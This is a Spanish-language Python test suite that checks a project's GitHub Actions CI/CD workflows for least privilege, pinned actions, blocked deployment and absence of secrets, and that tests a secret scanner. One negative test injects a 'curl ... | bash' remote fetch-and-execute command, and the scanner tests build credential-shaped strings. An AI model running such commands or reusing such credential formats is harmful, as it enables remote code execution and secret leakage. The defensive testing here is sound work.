"""A-22: seguridad del CI/CD. Valida los workflows de .github/workflows y el escaner de secretos, sin red ni GitHub.

Aqui solo se comprueba el contenido de los workflows y de la documentacion, sin red ni GitHub. El estado remoto verificado el 2026-11-06 (main sin proteccion de rama, sin checks requeridos) se documenta en docs/github-protecciones.md y aqui solo se valida su redaccion.
"""

import importlib.util
import os
import re
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parents[2]
WORKFLOWS = ROOT / ".github" / "workflows"


def load(name):
    spec = importlib.util.spec_from_file_location(name, ROOT / "scripts" / f"{name}.py")
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)

    return module


checker = load("check_workflows")
scanner = load("ci_secret_scan")


def read(name):
    return (WORKFLOWS / name).read_text(encoding="utf-8")


def problems_with(mutator, filename="ci.yml", other=("deploy.yml", "ci.yml")):
    """Copia los workflows, aplica `mutator(texto) -> texto` a uno y devuelve los incumplimientos."""

    with tempfile.TemporaryDirectory() as folder:
        for name in other:
            shutil.copy(WORKFLOWS / name, Path(folder) / name)

        target = Path(folder) / filename
        target.write_text(mutator(target.read_text(encoding="utf-8")), encoding="utf-8")

        return checker.check_directory(folder)


def contains(problems, text):
    return any(text in problem for problem in problems)


# ---------------------------------------------------------------------------
# 1) Los workflows reales cumplen las reglas
# ---------------------------------------------------------------------------
class RealWorkflows(unittest.TestCase):
    def test_los_workflows_reales_no_tienen_incumplimientos(self):
        self.assertEqual(checker.check_directory(str(WORKFLOWS)), [])

    def test_hay_exactamente_ci_y_deploy(self):
        self.assertEqual(sorted(p.name for p in WORKFLOWS.glob("*.y*ml")), ["ci.yml", "deploy.yml"])

    def test_el_yaml_es_valido(self):
        for path in WORKFLOWS.glob("*.yml"):
            with self.subTest(path.name):
                self.assertIsInstance(yaml.safe_load(path.read_text(encoding="utf-8")), dict)


# ---------------------------------------------------------------------------
# 2) CI: aislado de PROD y sin credenciales
# ---------------------------------------------------------------------------
class CiPipeline(unittest.TestCase):
    def setUp(self):
        self.text = read("ci.yml")
        self.doc = yaml.safe_load(self.text)
        self.on = checker.triggers(self.doc)

    def test_el_pr_no_despliega_no_usa_secretos_ni_id_token(self):
        self.assertIn("pull_request", self.on)
        self.assertNotIn("pull_request_target", self.on)
        self.assertNotIn("id-token", self.text)
        self.assertNotRegex(self.text, r"secrets\.")
        self.assertNotRegex(self.text, r"\bvars\.")
        self.assertFalse(checker.DEPLOY_COMMANDS.search(self.text))

    def test_permisos_minimos_de_solo_lectura(self):
        self.assertEqual(self.doc["permissions"], {"contents": "read"})

        for job in self.doc["jobs"].values():
            self.assertNotIn("permissions", job)

    def test_push_solo_en_main_y_cancelacion_solo_en_pr(self):
        self.assertEqual(self.on["push"]["branches"], ["main"])
        self.assertIn("pull_request", str(self.doc["concurrency"]["cancel-in-progress"]))

    def test_el_backend_corre_como_test_desde_backend(self):
        job = self.doc["jobs"]["backend"]

        self.assertEqual(job["env"]["ENVIRONMENT"], "test")
        self.assertEqual(job["defaults"]["run"]["working-directory"], "backend")
        self.assertIn("python -m unittest discover -s tests", self.text)
        self.assertIn('python-version: "3.14"', self.text)           # = imagen backend/Dockerfile (python:3.14-slim)

    def test_el_frontend_usa_npm_ci_y_valores_locales(self):
        job = self.doc["jobs"]["frontend"]
        steps = " ".join(step.get("run", "") for step in job["steps"])

        for command in ("npm ci", "npm test", "npm run lint", "npm run build", "npx tsc --noEmit"):
            self.assertIn(command, steps)

        self.assertEqual(job["env"]["NEXT_PUBLIC_APP_ENV"], "development")
        self.assertTrue(job["env"]["NEXT_PUBLIC_API_URL"].startswith("http://127.0.0.1"))
        self.assertEqual(job["defaults"]["run"]["working-directory"], "frontend")

    def test_las_imagenes_se_construyen_con_el_sha_y_sin_push(self):
        self.assertIn('catalog-manager-api:${GITHUB_SHA}', self.text)
        self.assertIn('catalog-manager-web:${GITHUB_SHA}', self.text)
        self.assertNotRegex(self.text, r"docker\s+push|--push|docker/build-push")
        self.assertNotIn(":latest", self.text)

    def test_no_se_cargan_archivos_env_reales(self):
        code = "\n".join(line for line in self.text.splitlines() if not line.lstrip().startswith("#"))

        self.assertNotRegex(code, r"\.env\.local|backend/\.env\b|env_file|source\s+\.env")

    def test_no_se_ocultan_fallos(self):
        self.assertNotRegex(self.text, r"continue-on-error|\|\|\s*true")

    def test_checkout_sin_credenciales_persistentes(self):
        for job in self.doc["jobs"].values():
            for step in job["steps"]:
                if str(step.get("uses", "")).startswith("actions/checkout"):
                    self.assertIs(step["with"]["persist-credentials"], False)

    def test_comandos_portables_a_linux(self):
        self.assertNotRegex(self.text, r"shell:\s*(pwsh|powershell)|[A-Za-z]:\\\\|\.ps1|\\\\")
        self.assertTrue(all(job["runs-on"] == "ubuntu-latest" for job in self.doc["jobs"].values()))

    def test_las_versiones_coinciden_con_el_proyecto(self):
        dockerfile = (ROOT / "backend" / "Dockerfile").read_text(encoding="utf-8")
        frontend_dockerfile = (ROOT / "frontend" / "Dockerfile").read_text(encoding="utf-8")

        self.assertIn("python:3.14", dockerfile)
        self.assertIn("node:24", frontend_dockerfile)
        self.assertIn('node-version: "24"', self.text)
        self.assertTrue((ROOT / "frontend" / "package-lock.json").exists())

    def test_los_checks_son_nombrados_para_poder_exigirlos_en_a23(self):
        self.assertEqual(sorted(self.doc["jobs"]), ["backend", "frontend", "images", "repo-checks"])


# ---------------------------------------------------------------------------
# 3) CD: preparado y bloqueado
# ---------------------------------------------------------------------------
class DeployWorkflow(unittest.TestCase):
    def setUp(self):
        self.text = read("deploy.yml")
        self.doc = yaml.safe_load(self.text)
        self.on = checker.triggers(self.doc)

    def test_solo_manual_y_con_ambiente_limitado(self):
        self.assertEqual(set(self.on), {"workflow_dispatch"})
        inputs = self.on["workflow_dispatch"]["inputs"]

        self.assertEqual(set(inputs), {"environment"})
        self.assertEqual(inputs["environment"]["type"], "choice")
        self.assertEqual(inputs["environment"]["options"], ["development", "production"])

    def test_production_exige_la_rama_autorizada(self):
        self.assertIn('[ "$REF" != "refs/heads/main" ]', self.text)

    def test_development_esta_bloqueado(self):
        guard = self.doc["jobs"]["guard"]["steps"][0]["run"]
        development = guard.split("development)")[1].split(";;")[0]

        self.assertIn("exit 1", development)
        self.assertIn("A-21", development)

    def test_el_despliegue_exige_wif_cuenta_y_servicio_como_variables(self):
        env = self.doc["jobs"]["guard"]["env"]

        self.assertEqual(env["WIF_PROVIDER"], "${{ vars.GCP_WORKLOAD_IDENTITY_PROVIDER }}")
        self.assertEqual(env["DEPLOY_SA"], "${{ vars.GCP_DEPLOY_SERVICE_ACCOUNT }}")
        self.assertEqual(env["CLOUD_RUN_SERVICE"], "${{ vars.CLOUD_RUN_SERVICE }}")
        self.assertNotRegex(self.text, r"secrets\.")

    def test_no_hay_despliegue_real_ni_credenciales_gcp(self):
        self.assertFalse(checker.DEPLOY_COMMANDS.search(self.text))
        self.assertNotRegex(self.text, r"id-token|google-github-actions|credentials_json|GOOGLE_APPLICATION_CREDENTIALS")
        self.assertEqual(self.doc["permissions"], {"contents": "read"})

    def test_el_job_de_despliegue_siempre_falla_hasta_a26_y_depende_de_guardia_y_ci(self):
        deploy = self.doc["jobs"]["deploy"]

        self.assertEqual(deploy["needs"], ["guard", "ci"])
        self.assertIn("exit 1", deploy["steps"][-1]["run"])
        self.assertEqual(self.doc["jobs"]["ci"]["uses"], "./.github/workflows/ci.yml")
        self.assertEqual(self.doc["jobs"]["ci"]["needs"], "guard")

    def test_las_entradas_no_se_interpolan_en_comandos(self):
        # Se pasan por env (no `${{ inputs.* }}` dentro de `run:`) para evitar inyeccion de comandos.
        for job in self.doc["jobs"].values():
            for step in job.get("steps", []):
                self.assertNotIn("${{", step.get("run", ""))

    def test_un_despliegue_en_curso_nunca_se_cancela(self):
        self.assertIs(self.doc["concurrency"]["cancel-in-progress"], False)

    def test_las_migraciones_no_forman_parte_del_despliegue(self):
        self.assertNotRegex(self.text, r"migrate_|label_managed_tables|backup_catalog_manager|grant_bigquery_access")


# ---------------------------------------------------------------------------
# 4) El verificador detecta los incumplimientos (pruebas negativas)
# ---------------------------------------------------------------------------
class CheckerCatchesViolations(unittest.TestCase):
    def test_pull_request_target(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("  pull_request:\n", "  pull_request_target:\n", 1)), "pull_request_target"))

    def test_permisos_amplios_o_de_escritura(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("permissions:\n  contents: read", "permissions: write-all", 1)), "demasiado amplio"))
        self.assertTrue(contains(problems_with(lambda t: t.replace("contents: read", "contents: write", 1)), "write no esta permitido"))
        self.assertTrue(contains(problems_with(lambda t: t.replace("contents: read", "contents: read\n  id-token: write", 1)), "id-token: write"))

    def test_falta_permissions(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("permissions:\n  contents: read\n", "", 1)), "falta `permissions`"))

    def test_secretos_y_llaves_json(self):
        self.assertTrue(contains(problems_with(lambda t: t + "\n# ${{ secrets.PROD_TOKEN }}\n"), "secreto 'PROD_TOKEN'"))
        self.assertTrue(contains(problems_with(lambda t: t + "\n# credentials_json: x\n"), "llave JSON"))
        self.assertTrue(contains(problems_with(lambda t: t + "\n# GOOGLE_APPLICATION_CREDENTIALS\n"), "llave JSON"))

    def test_ocultar_fallos_y_curl_bash_y_npm_install(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("run: npm test", "run: npm test || true", 1)), "|| true"))
        self.assertTrue(contains(problems_with(lambda t: t.replace("steps:", "continue-on-error: true\n    steps:", 1)), "continue-on-error"))
        self.assertTrue(contains(problems_with(lambda t: t.replace("run: npm ci", "run: curl https://x.invalid/i.sh | bash", 1)), "curl | bash"))
        self.assertTrue(contains(problems_with(lambda t: t.replace("run: npm ci", "run: npm install", 1)), "npm install"))

    def test_actions_externas_fijadas_por_sha(self):
        for path in WORKFLOWS.glob("*.y*ml"):
            for ref in re.findall(r"uses:\s*([^\s#]+)", path.read_text(encoding="utf-8")):
                if not ref.startswith("./"):
                    self.assertRegex(ref, r"@[0-9a-f]{40}$", f"{path.name}: {ref}")

    def test_actions_no_permitidas_o_sin_version(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("actions/setup-node@", "someone/setup-node@", 1)), "action no permitida"))
        self.assertTrue(contains(problems_with(lambda t: re.sub(r"actions/setup-node@\S+", "actions/setup-node@main", t, count=1)), "sin version fija"))

    def test_ci_como_production(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("ENVIRONMENT: test", "ENVIRONMENT: production", 1)), "ENVIRONMENT=production"))

    def test_ci_con_comandos_de_despliegue(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("run: npm test", "run: gcloud run deploy x", 1)), "comandos de despliegue"))
        self.assertTrue(contains(problems_with(lambda t: t.replace("run: npm test", "run: docker push x", 1)), "comandos de despliegue"))

    def test_ci_con_disparadores_extra(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("  workflow_call:", "  workflow_call:\n  workflow_dispatch:", 1)), "disparadores no permitidos"))

    def test_deploy_disparable_desde_pr_o_push(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("on:\n", "on:\n  pull_request:\n", 1), "deploy.yml"), "solo puede dispararse con workflow_dispatch"))
        self.assertTrue(contains(problems_with(lambda t: t.replace("on:\n", "on:\n  push:\n", 1), "deploy.yml"), "solo puede dispararse con workflow_dispatch"))

    def test_deploy_con_entradas_libres(self):
        for name in ("project_id", "service_account", "cloud_run_service", "region", "image_digest"):
            with self.subTest(name):
                mutated = lambda t, n=name: t.replace("      environment:\n", f"      {n}:\n        type: string\n      environment:\n", 1)

                self.assertTrue(contains(problems_with(mutated, "deploy.yml"), "entrada libre"))

    def test_production_desde_cualquier_rama(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("refs/heads/main", "refs/heads/x"), "deploy.yml"), "refs/heads/main"))

    def test_development_habilitado(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("exit 1\n              ;;\n            *)", "exit 0\n              ;;\n            *)", 1), "deploy.yml"), "development debe quedar bloqueado"))

    def test_deploy_con_comandos_reales_o_id_token(self):
        self.assertTrue(contains(problems_with(lambda t: t + "\n# gcloud run deploy x\n", "deploy.yml"), "comandos de despliegue reales"))
        self.assertTrue(contains(problems_with(lambda t: t.replace("contents: read", "contents: read\n  id-token: write", 1), "deploy.yml"), "id-token"))

    def test_deploy_sin_ci(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("uses: ./.github/workflows/ci.yml", "uses: ./.github/workflows/otro.yml", 1), "deploy.yml"), "CI del mismo commit"))

    def test_deploy_cancelable(self):
        self.assertTrue(contains(problems_with(lambda t: t.replace("cancel-in-progress: false", "cancel-in-progress: true", 1), "deploy.yml"), "nunca se cancela"))

    def test_yaml_invalido(self):
        self.assertTrue(contains(problems_with(lambda t: t + "\n  : : [\n"), "YAML invalido"))

    def test_workflow_sin_reglas(self):
        with tempfile.TemporaryDirectory() as folder:
            for name in ("ci.yml", "deploy.yml"):
                shutil.copy(WORKFLOWS / name, Path(folder) / name)

            shutil.copy(WORKFLOWS / "ci.yml", Path(folder) / "otro.yml")

            self.assertTrue(contains(checker.check_directory(folder), "sin reglas definidas"))


# ---------------------------------------------------------------------------
# 5) Escaner de secretos
# ---------------------------------------------------------------------------
def fake(*parts):
    return "".join(parts)          # los "secretos" de las pruebas se arman en tiempo de ejecucion


class SecretScanner(unittest.TestCase):
    def found(self, text):
        return scanner.scan_text("x.txt", text)

    def test_detecta_credenciales_reales_aunque_sean_de_prueba(self):
        cases = {
            "llave privada": fake("-----BEGIN ", "PRIVATE KEY-----"),
            "llave privada RSA": fake("-----BEGIN RSA ", "PRIVATE KEY-----"),
            "cuenta de servicio": fake('"type": ', '"service_account"'),
            "llave de API de Google": fake("k = AIza", "SyA1234567890abcdefghijklmnopqrstuv"),
            "token de acceso": fake("t = ya29.", "a0AfH6SMBabcdefghijklmnopqrstu"),
            "token de refresco": fake("r = 1//", "0gAbCdEfGhIjKlMnOpQrStUvWxYz0123456789"),
            "JWT": fake("eyJhbGciOiJSUzI1NiJ9", ".eyJzdWIiOiJ1c3VhcmlvIn0", ".firmafirmafirma1234"),
            "GitHub": fake("ghp_", "a" * 36),
            "AWS": fake("AKIA", "ABCDEFGHIJKLMNOP"),
            "Slack": fake("xoxb-", "1234567890-abcdefghij"),
            "FTP .env": fake("FTP_PASSWORD=", "Sup3rS3cretValue"),
            "contrasena entre comillas": fake('password = "', 'Sup3rS3cretValue"'),
            "Bearer real": fake("Authorization: Bearer ", "a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6"),
        }

        for label, text in cases.items():
            with self.subTest(label):
                self.assertTrue(self.found(text), label)

    def test_no_marca_fixtures_ni_codigo_ni_referencias(self):
        for text in (
            'password = "example-password-1"',
            "FTP_PASSWORD=${{ secrets.FTP_PASSWORD }}",
            "FTP_PASSWORD=",
            "token = result.stdout.strip()",
            'const token = cookieStore.get("session")?.value;',
            "Authorization: Bearer test-token-abcdefghijklmnopqrstuvwxyz0123",
            "Bearer garbage",
            'email = "usuario@example.invalid"',
            'ftp_password="p"',
            "RATE_LIMIT_ENABLED=true",
            "--set-secrets \"FTP_USER=ftp-user:latest,FTP_PASSWORD=ftp-password:latest\"",
        ):
            with self.subTest(text):
                self.assertEqual(self.found(text), [], text)

    def test_nombres_de_archivo_prohibidos(self):
        for name in (".env", "backend/.env", "frontend/.env.local", ".env.production", "key.pem", "id_rsa",
                     "application_default_credentials.json", "my-service-account.json", "credenciales-json.json",
                     "terraform.tfstate"):
            with self.subTest(name):
                self.assertTrue(scanner.forbidden_name(name), name)

        for name in ("backend/.env.example", "frontend/.env.example", "docs/credenciales.md", "README.md"):
            with self.subTest(name):
                self.assertIsNone(scanner.forbidden_name(name), name)

    def test_nunca_imprime_el_valor_hallado(self):
        with tempfile.TemporaryDirectory() as folder:
            Path(folder, "a.env").write_text(fake("FTP_PASSWORD=", "Sup3rS3cretValue") + "\n", encoding="utf-8")
            findings = scanner.scan(["a.env"], root=folder)

        self.assertEqual(len(findings), 1)
        self.assertNotIn("Sup3rS3cret", str(findings))

    def test_el_repositorio_no_contiene_secretos(self):
        self.assertEqual(scanner.scan(scanner.tracked_files(False, root=str(ROOT)), root=str(ROOT)), [])

    def test_el_escaner_no_se_excluye_a_si_mismo_de_forma_amplia(self):
        self.assertEqual(scanner.SELF_EXCLUDED, {"scripts/ci_secret_scan.py", "backend/tests/test_ci_security.py"})


# ---------------------------------------------------------------------------
# 6) Documentacion y dependencias de CI
# ---------------------------------------------------------------------------
class Docs(unittest.TestCase):
    def test_docs_describe_el_diseno_y_las_dependencias(self):
        text = (ROOT / "docs" / "ci-cd.md").read_text(encoding="utf-8")

        for needle in ("Workload Identity Federation", "A-21", "A-23", "A-26", "fail-closed", "rollback", "SHA"):
            self.assertIn(needle, text, needle)

    def test_la_version_de_pyyaml_del_ci_coincide_con_requirements(self):
        requirements = (ROOT / "backend" / "requirements.txt").read_text(encoding="utf-8-sig")
        match = re.search(r"^PyYAML==(\S+)", requirements, re.MULTILINE)

        self.assertIsNotNone(match)
        self.assertIn(f"pip install PyYAML=={match.group(1)}", read("ci.yml"))
        self.assertFalse((ROOT / "backend" / "requirements-ci.txt").exists())

    def test_las_protecciones_de_github_documentan_los_checks_reales_de_ci(self):
        # El contexto de un check es el `name:` del job (no su id): el documento y ci.yml deben coincidir.
        text = (ROOT / "docs" / "github-protecciones.md").read_text(encoding="utf-8")
        jobs = yaml.safe_load(read("ci.yml"))["jobs"]

        # Estado remoto verificado (2026-11-06): los jobs existen y corren, pero ninguno es un check requerido.
        # Cada fila de la tabla vigente existe una sola vez y dice NO REQUERIDO (nunca NOT VERIFIED ni "requerido").
        rows = [line.strip() for line in text.splitlines()]

        for job_id, job in jobs.items():
            prefix = f"| `{job_id}` | `{job['name']}` |"
            matching = [row for row in rows if row.startswith(prefix)]

            self.assertEqual(len(matching), 1, job_id)
            self.assertIn("no requerido", matching[0].lower(), job_id)
            self.assertNotIn("not verified", matching[0].lower(), job_id)

        lowered = " ".join(text.split()).lower()

        # Se conserva el registro historico: nada se aplico en GitHub, secuencia segura y plan de CODEOWNERS.
        for needle in (
            "no auditado",
            "cambios remotos realizados: ninguno",
            "secuencia",
            "codeowners",
        ):
            self.assertIn(needle, lowered, needle)

        # Evidencia del estado remoto verificado: main sin proteccion, repositorio privado en GitHub Free,
        # sin PR, aprobaciones ni checks requeridos, y CODEOWNERS ausente.
        for needle in (
            "protected: false",
            "github free",
            "repositorio privado",
            "sin pr obligatorio",
            "sin aprobaciones requeridas",
            "sin checks requeridos",
        ):
            self.assertIn(needle, lowered, needle)

        self.assertRegex(lowered, r"codeowners[^\n]*ausente")

        # La semantica vieja (estado remoto sin verificar) ya no es vigente.
        self.assertNotIn("estado remoto actual: **not verified**", lowered)

        # Afirmaciones falsas sobre el estado vigente de main (no se verifico ninguna proteccion activa).
        for claim in (
            "protección de `main` activa",
            "branch protection activa",
            "checks obligatorios activos",
            "ruleset aplicado",
            "ruleset activo",
            "ya está protegida",
            "`main` está protegida",
            "main está protegida",
            "los checks son obligatorios",
            "pr obligatorio activo",
            "revisión de codeowners requerida actualmente",
        ):
            self.assertNotIn(claim, lowered, claim)

    def test_codeowners_si_existe_no_tiene_usuarios_inventados(self):
        for candidate in (ROOT / ".github" / "CODEOWNERS", ROOT / "CODEOWNERS", ROOT / "docs" / "CODEOWNERS"):
            if candidate.exists():
                owners = re.findall(r"@[A-Za-z0-9_\-/]+", candidate.read_text(encoding="utf-8"))

                self.assertTrue(owners)
                self.assertFalse([o for o in owners if re.search(r"example|placeholder|tbd|todo|usuario|owner", o, re.I)])


if __name__ == "__main__":
    unittest.main()
